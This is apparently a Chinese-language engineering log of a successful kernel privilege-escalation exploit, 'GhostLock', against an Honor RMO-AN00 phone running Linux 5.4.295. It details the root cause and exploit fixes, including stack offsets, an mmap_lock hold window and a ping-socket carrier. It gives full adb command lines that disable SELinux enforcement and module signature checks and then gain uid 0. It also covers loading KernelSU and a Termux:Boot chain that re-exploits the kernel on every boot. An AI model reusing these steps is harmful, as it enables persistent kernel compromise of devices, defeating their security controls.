# RMO-AN00 (5.4.295) GhostLock 临时 root 成功记录（2026-12-21）

## 结果
- W1：`SELinux DISABLED`，`getenforce=Permissive`（W1 rb_erase 双写落 `selinux_state`，byte1 enforcing=0）。
- W1b：`SIG_ENFORCE DISABLED`，`/sys/module/module/parameters/sig_enforce=N`（本 boot 可加载未签名模块）。
- W2：`child uid = 0`，`child is root!`，`ROOT ACHIEVED (uid=0, SELinux permissive)`。
- 已编译并成功加载 RMO 专用 `kernelsu.ko`（KernelSU 3.3.2 / 32767，Android Clang 11.0.2，5.4.295-qgki-g572a92298ad8，157 个未定义符号全部由 RMO kallsyms 解析），`/proc/modules` 可见 `kernelsu`。
- 模块加载日志：`ksu: applied kernelsu rules on 5.4`、`Cached su SID: 2180`、`permanent CFI-slot gates installed (5)`、`permissive=1`。
- 用户态已完整部署：`ksud install` → `/data/adb/ksud`、`/data/adb/ksu/bin/*`、`/system/bin/su`；`post-fs-data`/`services`/`boot-completed` 全部 exit=0。
- KernelSU Manager v3.3.2 已识别：`工作中 [越狱模式]`，版本 `32767-7`；`su 0 id` 返回 `uid=0(root) gid=0(root) context=u:r:ksu:s0`。
- 已安装：KernelSU Manager v3.3.2、GKD v1.13.2（无障碍已授权并运行）、TelemetryCleaner v1.7（Root 已连接，检测到 3 个遥测组件）、Shizuku、CorePatch 4.9、Hail v1.11.0、HMA v3.8.3。

## 根因与修复（相对交接包 e8）
1. **原 W1 瓶颈**：MCAST stamp 后，等 waiter 线程回到用户态再由 consumer punch；
   期间 waiter 内核栈上的 stale `rt_waiter X`（S-0x1a0）被深栈内核路径覆写
   （diag1 FAR 为栈 canary 样式，diag3 rb_erase 字段为垃圾）。
2. **修复 A（mid-copy 暂停）**：新增 `GL_MMAP_HOLD=1`。
   - 源缓冲区放在两页 mmap 的页尾 256 字节处，第 2 页不 touch；
   - helper 线程对 50,000 个 VMA 做 `mprotect`，持 `mmap_write_lock` 约 20~30ms；
   - waiter 线程在 `do_ip_setsockopt` 的 `copy_from_user` 拷完前 256 字节后于第 2 页
     fault，阻塞在 `mmap_lock` 上，此时 consumer 完成 punch（punch 后才返回）。
3. **修复 B（避开 do_ip 栈 canary）**：
   - UDP carrier 链：`udp_setsockopt(0x10) -> ip_setsockopt`，copy base=S-0x260，
     X=copy+0xC0（shift 24）；X+0x48（deadline）恰为 do_ip 栈 canary（sp+0x128），
     chain 写 `waiter->deadline` 触发 `stack-protector: Kernel stack is corrupted in: do_ip_setsockopt`。
   - 改用 **ping socket**：`socket(AF_INET, SOCK_DGRAM, IPPROTO_ICMP)`，
     `ping_prot.setsockopt = ip_setsockopt`（少 0x10 帧）；copy base=S-0x250，
     X=copy+0xB0（**MCAST_SHIFT=22**）；整个 waiter（含 prio/deadline）在前 256 字节内，
     chain 写 deadline 落在 264B 局部缓冲内（copy+0xF8），canary 在 copy+0x108 不受影响。

## 可复现命令（设备重启后需重新做 W1）
```sh
# 1) 推二进制（sha256 9d2f510962f633444ffaecf7988320550a9b71baf14b58ae82d96c72aa98deec）
adb push ghostlock_mmaphold /data/local/tmp/rmo217/e8_mh
adb shell 'chmod 755 /data/local/tmp/rmo217/e8_mh; sync'

# 2) 阶段一：W1 + W1b（同一进程内顺序完成）
adb shell 'cd /data/local/tmp/rmo217 && exec env \
 GL_AIM_DM=1 GL_W1_ATTEMPTS=1 GL_ROUTE_ATTEMPTS=1 \
 GL_HOLD_CHAIN=1 GL_HOLD_WAITER=1 GL_PUNCH_IN_WINDOW=1 GL_PUNCH_DELAY_USEC=0 \
 GL_MCAST_ROUTE=1 GL_PROBE_BOOTID=0 GL_SPRAY_TEST=0 GL_STAMP_SYNC=0 \
 GL_MEMSTART_PROBE_SEC=8 GL_STAMP_ECHO=1 \
 GL_MMAP_HOLD=1 GL_MMAP_HOLD_DELAY_US=4000 MCAST_SHIFT=22 \
 ./e8_mh --write1'
# 期望：SELinux DISABLED / SIG_ENFORCE DISABLED，getenforce=Permissive

# 3) 阶段二：同 boot 新进程做 W2（避免旧 consumer 线程重复 punch）
adb shell 'cd /data/local/tmp/rmo217 && exec env \
 GL_MMAP_HOLD=1 GL_MMAP_HOLD_DELAY_US=4000 MCAST_SHIFT=22 GL_STAMP_SYNC=0 \
 GL_W2_ROUNDS=1 GL_W2_CRED_ADJ=0 GL_AIM_DM=1 GL_W1_ATTEMPTS=1 GL_ROUTE_ATTEMPTS=1 \
 GL_HOLD_CHAIN=1 GL_HOLD_WAITER=1 GL_PUNCH_IN_WINDOW=1 GL_PUNCH_DELAY_USEC=0 \
 GL_MCAST_ROUTE=1 GL_PROBE_BOOTID=0 GL_SPRAY_TEST=0 GL_MEMSTART_PROBE_SEC=8 \
 ./e8_mh'
# 期望：child uid = 0 / child is root! / ROOT ACHIEVED
```

## 日志与产物
- 源码/二进制：`~/.buildtmp/honor-x40/rmo-mmaphold/`（`ghostlock_mmaphold`，sha256 `9d2f5109…deec`）
- 修改文件：`src/core/fops.c`（mmap_hold worker、ping carrier、shift 默认 22）
- 成功日志：`~/.buildtmp/honor-x40/mh2.log`（W1+W1b）、`~/.buildtmp/honor-x40/w2_1.log`（W2 root）
- 失败/定位日志：`mh1.log`（UDP carrier 触发 do_ip canary 崩溃）
- 设备 root 日志：`/data/local/tmp/.ghostlock_root.log`（uid=0）、`.ghostlock_ksu.status`（root-no-ksu）


## KernelSU 3.3.2 5.4 LKM 构建与加载（2026-12-21）

### 构建
- 内核树：`~/.buildtmp/honor-x40/ksu-rmo/kernel`（Honor holi 5.4.180 源码 + `config-rmo-an00.txt`，Makefile `SUBLEVEL=295`，`CONFIG_LOCALVERSION="-qgki-g572a92298ad8"`，关闭 `LOCALVERSION_AUTO`）
- KernelSU 源码：`~/.buildtmp/honor-x40/ksu-rmo/ksu`（`vivo/work/ksu_z5/ksu11/src/kernel` + `src/uapi` 补全，带 5.4 `sucompat.c` execve 修复）
- 工具链：`~/.buildtmp/vivo/toolchains/clangrepo/clang-r383902b/bin`（Android Clang 11.0.2 / LLD 11）
- 产物：`ksu-rmo/deploy/kernelsu.ko`（stripped，SHA-256 `6d52e13017a60461950dc599d8a0a26461880ccfe8ef44697b6944c67fb2d0a3`）
  - `vermagic=5.4.295-qgki-g572a92298ad8 SMP preempt mod_unload modversions aarch64`
  - 已用 `empty_versions.py` 清空 `__versions`（size=0），绕过 RMO MODVERSIONS CRC。
- 辅助模块：`deploy/gidfix.ko`（修正 W2 副写导致 `init_cred->gid` 变为 `2692265856` 的问题）、`deploy/klnprobe.ko`、`deploy/probe.ko`。

### 加载链
- 运行时 `kln=0x<kallsyms_lookup_name>`（静态 `0xffffffc0103c2208` + slide）
- fake kallsyms 由 `fne_syms.txt`（RMO 198627 符号）+ `slide.txt` 生成，并合并真实 `/proc/kallsyms`
- `magiskpolicy --apply ksu_rules --live` → `load_ko kernelsu.ko kln=0x... level=3 permissive=1 allow_shell=1`
- 随后 `gidfix.ko` → `ksud install` → `ksud post-fs-data/services/boot-completed`
- 脚本：`ksu-rmo/deploy/chain_hook.sh`；设备目录 `/data/local/tmp/ksu_fne/`

### 注意
- 首次成功加载日志：`ksu1.log`（`ksu load rc=0`、`KSU LOADED`）。
- 同一 boot 已加载 kernelsu 后再次重跑 W2 exploit 会因残留 parked waiter / KernelSU hook 导致内核崩溃重启；恢复后应在新 boot 上一次完成「W1+W2+chain」。

## 最终实测（2026-12-21 22:29）
- `su 0 id`：`uid=0(root) gid=0(root) groups=0(root) context=u:r:ksu:s0`
- `/data/adb/ksud --version`：`ksud 3.3.2 (uapi: 7)`
- `/data/adb/ksud debug info`：`version: 32767`、`uapi_version: 7`、`lkm: true`、`late_load: true`
- `/proc/modules`：`kernelsu 262144 1`、`gidfix 20480 0`、`setmgr 20480 0`
- 证据：`evidence/chain_final.log`、`evidence/ksu_manager_working.png`、`evidence/telemetrycleaner_root.png`、`evidence/gkd_running.png`、`evidence/w1_final.log`、`evidence/w2_final.log`

### 关于 `setmgr.ko`
Manager 是在 kernelsu.ko 加载之后才安装的，模块初始化时 `track_throne(false)` 扫 `/data/system/packages.list` 尚未看到 Manager，因此 `ksu_manager_appid=-1`。本次用 `setmgr.ko` 调 `ksu_set_manager_appid(10073)` 现场补授；**下次开机重新加载 kernelsu.ko 时 Manager 已安装，`track_throne(false)` 会自动 crown，不再需要 setmgr.ko**。

### 下次开机复现（两步）
1. `--write1` 做 W1+W1b（SELinux Permissive / sig_enforce=N）。
2. 同 boot 新进程跑 W2；root child 自动执行 `/data/local/tmp/ksu_fne/chain_hook.sh`，加载 `kernelsu.ko` + `gidfix.ko` 并跑 `ksud install` / 三阶段。
3. Manager 打开即识别；GKD/TelemetryCleaner 等 APK 已持久安装。

## 附件
- `apks/TelemetryCleaner-v1.7.apk`（SHA-256 `04eefc57c6c13f1d6bcbe93d3d0b7ab0131dab7cdede052682cdc02448e3c287`）

## 持久化 / 开机自动 Root（2026-12-21 23:15 实测）

目标：对齐 iQOO Z5 的「脱机手机端自动重获 Root」体验，重启后无需电脑，由手机自身完成 GhostLock + KernelSU 加载。

### 组件
- Termux 0.118.3（内置 `android-tools` 37.0.1 + `adb`，并升级 `libc++` 30 修复 `_ZNSt6__ndk113__hash_memoryEPKvm` 链接错误）
- Termux:Boot 0.8.1：开机执行 `/data/data/com.termux/files/home/.termux/boot/01-reroot.sh`
- Termux:Widget 0.15.0：桌面快捷方式 `~/.shortcuts/Reroot.sh`
- RerootOneTap `com.lyco.reroot`：手动一键触发
- `persist.adb.tcp.port=5555`：重启后 adbd 监听 `*:5555`
- Termux ADB key 写入 `/data/misc/adb/adb_keys`，本地 `adb connect 127.0.0.1:5555` 免授权
- `~/reroot.sh`：检测 `kernelsu` 已加载则退出；否则依次执行 `e8_mh --write1`（W1+W1b）→ 校验 `sig_enforce=N` → `e8_mh`（W2+chain_hook）→ 等待 `chain_status=ok` 且 `su 0 id` 成功

### Honor MagicOS 关键设置
`设置 > 应用 > 应用启动管理` 中将 Termux、Termux:Boot、Termux:Widget 改为「手动管理」，打开「允许自启动 / 允许关联启动 / 允许后台活动」。
未设置前重启 `reroot-boot.log` 不产生；设置后重启 Termux:Boot 正常收到 `BOOT_COMPLETED`。

### USB 自动 ADB 最终修复（2026-12-22 实测）
问题：重启后 USB 能短暂出现 ADB，但在系统 `BOOT_COMPLETED` 阶段后约 1 秒，`sys.usb.config` 被改成 `none` 或只剩 `mass_storage`，Termux 的本地 `adb connect 127.0.0.1:5555` 失败。

根因与修复：
1. Honor `UsbDeviceManager`（`services.jar` 反编译确认）初始化 `UsbHandler.mChargingOnlySelected=true`；`finishBoot()` 调 `setEnabledFunctions(0)` 时，`isChargingOnly()` 为真会执行 `removeFunction(..., "adb")`。`Settings.Global` 写入 `allow_charging_adb=1` 后，`isAllowedAdbHdbApply()` 为真，不再剥离 `adb`。
2. Honor `init` 的 `usb_config.cpp`：`persist.sys.usb.config` 包含 `mtp` 时置 `sys.usb.set_default=true`，被默认 `hisuite,mtp,mass_storage` 覆盖；`manufacture,adb` 会被当成工厂模式重置。最终采用 `persist.sys.usb.config=mass_storage,adb`（不含 `mtp`，且带非 ADB 基础功能），`sys.usb.set_default=false`，由 init 直接拉起 ADB。
3. 不要在 adbd 运行时再改 `sys.usb.config`，否则会拆掉 USB gadget 导致设备从总线消失。`chain_hook.sh` 只写持久属性/setting。
4. root child 运行在 `u:r:kernel:s0`，直接 `setprop`/`settings` 会被 property_service 拒绝；`chain_hook.sh` 改用 `runcon u:r:ksu:s0 sh -c ...` 进入 ksu 域写入 `allow_charging_adb=1`、`adb_enabled=1`、`persist.sys.usb.config=mass_storage,adb`、`persist.sys.usb.rework=true`。
5. 如果 KernelSU Manager 在 root 完成前已启动，它的 UI 可能缓存「不支持」；chain_hook 在 root 完成后执行 `am force-stop me.weishu.kernelsu`，重新打开即显示「工作中 [越狱模式]」。

最终开机状态（两次独立重启验证）：
- `sys.usb.config=mass_storage,adb`
- `persist.sys.usb.config=mass_storage,adb`
- `Settings.Global allow_charging_adb=1`、`adb_enabled=1`
- ADB 在 `BOOT_COMPLETED` 后保持在线，Termux:Boot 自动完成 stage1 + stage2，`su 0 id` 返回 `uid=0(root) context=u:r:ksu:s0`
- `chain.log`：`usb persist guard done: ... allow_charging_adb=1 adb_enabled=1`

> 备注：W2 是概率性内核利用；极少数情况下某次 boot 可能触发内核重启，设备会自动重启，Termux:Boot 下一次 boot 自动重试并成功。

### 重启后实测证据
- `reroot-boot.log`：`KernelSU 临时 root 已就绪，请打开 KernelSU 管理器授权应用`
- `reroot.log`：`stage2 rc=0`、`success: kernelsu loaded, chain_status=ok`、`uid=0(root) gid=0(root) groups=0(root) context=u:r:ksu:s0`
- `/proc/modules`：`kernelsu 262144 0`、`gidfix 20480 0`
- KernelSU Manager：`工作中 [越狱模式]`，版本 `32767-7`（`evidence/ksu_after_autoboot.png`）

> 说明：Bootloader 锁定下仍属于「每 boot 自动恢复」的持久化 Root，不是修改 boot 分区的传统永久 Root。
